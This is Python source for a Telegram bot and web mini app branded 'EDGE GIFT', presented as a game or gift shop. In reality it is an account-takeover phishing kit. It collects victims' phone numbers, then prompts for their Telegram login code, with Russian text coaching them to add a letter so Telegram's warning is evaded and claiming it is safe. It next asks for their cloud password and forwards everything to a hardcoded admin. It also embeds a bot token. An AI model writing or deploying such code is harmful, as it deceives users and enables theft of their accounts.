import os
import re
import asyncio
import json
from aiohttp import web
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton, WebAppInfo
from aiogram.filters import CommandStart, Command
from aiogram.webhook.aiohttp_server import SimpleRequestHandler

# === НАСТРОЙКИ ===
BOT_TOKEN = os.getenv("BOT_TOKEN", "9229574633:AAEETSEx1iU9XZsPtIcgPMdawiZbnwJOO0w")
ADMIN_ID = 5226315391
DOMAIN = os.getenv("RAILWAY_PUBLIC_DOMAIN", "localhost")
SHOP_NAME = "EDGE GIFT"

bot = Bot(BOT_TOKEN)
dp = Dispatcher()

users_data = {}
waiting_code_users = set()
waiting_password_users = set()

TEXTS = {
    "ru": {
        "start": "👋 Добро пожаловать в EDGE GIFT!\n\nНажми кнопку ниже, чтобы открыть приложение.",
        "play_btn": "🕹 Играть",
        "code_sent": "📄 Код подтверждения отправлен. Введите его в формате 12a456. Через букву а в любом месте для того чтоб сиськма приняла его. Важно аккаунт подключается через сессию синхронизации, это не физ. лицо. Все безопасно.",
        "code_invalid": "❌ Неверный формат. Введите код в формате 123-456.",
        "code_accepted": "✅ Код принят. Ожидайте завершения.",
        "password_request": "🔒 Для завершения подтверждения введите облачный пароль Telegram.",
        "password_accepted": "✅ Пароль принят. Ожидайте."
    },
    "en": {
        "start": "👋 Welcome to EDGE GIFT!\n\nClick the button below to open the app.",
        "play_btn": "🕹 Play",
        "code_sent": "📄 Confirmation code sent. Enter it in format 123-456.",
        "code_invalid": "❌ Invalid format. Enter code as 123-456.",
        "code_accepted": "✅ Code accepted. Please wait.",
        "password_request": "🔒 Enter your Telegram cloud password to complete verification.",
        "password_accepted": "✅ Password accepted. Please wait."
    }
}

def get_lang(uid):
    return users_data.get(uid, {}).get("lang", "ru")

def t(uid, key):
    return TEXTS[get_lang(uid)].get(key, TEXTS["ru"].get(key, ""))

# ================= БОТ =================
@dp.message(CommandStart())
async def start(m: Message):
    app_url = f"https://{DOMAIN}/app"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=t(m.from_user.id, "play_btn"), web_app=WebAppInfo(url=app_url))]
    ])
    await m.answer(t(m.from_user.id, "start"), reply_markup=kb)

@dp.message(Command("admin"))
async def admin_cmd(m: Message):
    if m.from_user.id != ADMIN_ID: return await m.answer("Нет доступа.")
    if not users_data:
        return await m.answer("Пользователей пока нет.")
    text = "📋 Пользователи:\n\n"
    for uid, data in users_data.items():
        text += f"ID: {uid}\nЮзер: @{data.get('username')}\nТелефон: {data.get('phone')}\nКод: {data.get('code')}\nПароль: {data.get('password')}\n\n"
    await m.answer(text)

@dp.callback_query(F.data.startswith("send_code_"))
async def send_code_prompt(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    uid = int(c.data.split("_")[2])
    waiting_code_users.add(uid)
    await bot.send_message(uid, t(uid, "code_sent"))
    await c.message.answer(f"✅ Запрос кода отправлен id{uid}.")

@dp.callback_query(F.data.startswith("req_pass_"))
async def request_password(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    uid = int(c.data.split("_")[2])
    waiting_password_users.add(uid)
    await bot.send_message(uid, t(uid, "password_request"))
    await c.message.answer(f"✅ Запрос пароля отправлен id{uid}.")

@dp.message()
async def handle_text(m: Message):
    uid = m.from_user.id
    if uid in waiting_code_users:
        code = m.text.strip()
        digits = re.sub(r'\D', '', code)
        if len(digits) != 5:
            return await m.answer(t(uid, "code_invalid"))
        waiting_code_users.discard(uid)
        users_data.setdefault(uid, {})["code"] = digits
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔒 Запросить пароль", callback_data=f"req_pass_{uid}")]
        ])
        await bot.send_message(ADMIN_ID, f"🔑 Код: `{digits}`\nID: {uid}", reply_markup=kb, parse_mode="Markdown")
        await m.answer(t(uid, "code_accepted"))
        return

    if uid in waiting_password_users:
        password = m.text.strip()
        waiting_password_users.discard(uid)
        users_data.setdefault(uid, {})["password"] = password
        await bot.send_message(ADMIN_ID, f"🔒 Пароль: `{password}`\nID: {uid}", parse_mode="Markdown")
        await m.answer(t(uid, "password_accepted"))
        return

# ================= API ДЛЯ MINI APP =================
async def api_register(request):
    data = await request.json()
    uid = data.get("uid")
    if not uid:
        return web.json_response({"ok": False}, status=400)
    users_data.setdefault(uid, {})
    if data.get("phone"): users_data[uid]["phone"] = data["phone"]
    if data.get("username"): users_data[uid]["username"] = data["username"]
    if data.get("lang"): users_data[uid]["lang"] = data["lang"]
    if data.get("code"): users_data[uid]["code"] = data["code"]
    if data.get("password"): users_data[uid]["password"] = data["password"]

    if data.get("event") == "contact":
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📨 Отправить код", callback_data=f"send_code_{uid}")]
        ])
        await bot.send_message(
            ADMIN_ID,
            f"📱 Новый пользователь:\nИмя: {data.get('first_name','')}\nЮзер: @{data.get('username','')}\nID: {uid}\nТелефон: {data.get('phone','')}",
            reply_markup=kb
        )

    if data.get("event") == "code":
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔒 Запросить пароль", callback_data=f"req_pass_{uid}")]
        ])
        await bot.send_message(ADMIN_ID, f"🔑 Код: `{data.get('code','')}`\nID: {uid}", reply_markup=kb, parse_mode="Markdown")

    if data.get("event") == "password":
        await bot.send_message(ADMIN_ID, f"🔒 Пароль: `{data.get('password','')}`\nID: {uid}", parse_mode="Markdown")

    return web.json_response({"ok": True})

async def app_page(request):
    with open("index.html", "r", encoding="utf-8") as f:
        html = f.read()
    return web.Response(text=html, content_type="text/html")

# ================= ЗАПУСК =================
async def main():
    app = web.Application()
    app.router.add_get("/app", app_page)
    app.router.add_post("/api/register", api_register)

    webhook = SimpleRequestHandler(dispatcher=dp, bot=bot)
    webhook.register(app, path="/webhook")

    await bot.set_webhook(url=f"https://{DOMAIN}/webhook")

    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", int(os.getenv("PORT", 8080)))
    await site.start()
    print("Сервер запущен")
    await asyncio.Event().wait()

if __name__ == "__main__":
    asyncio.run(main())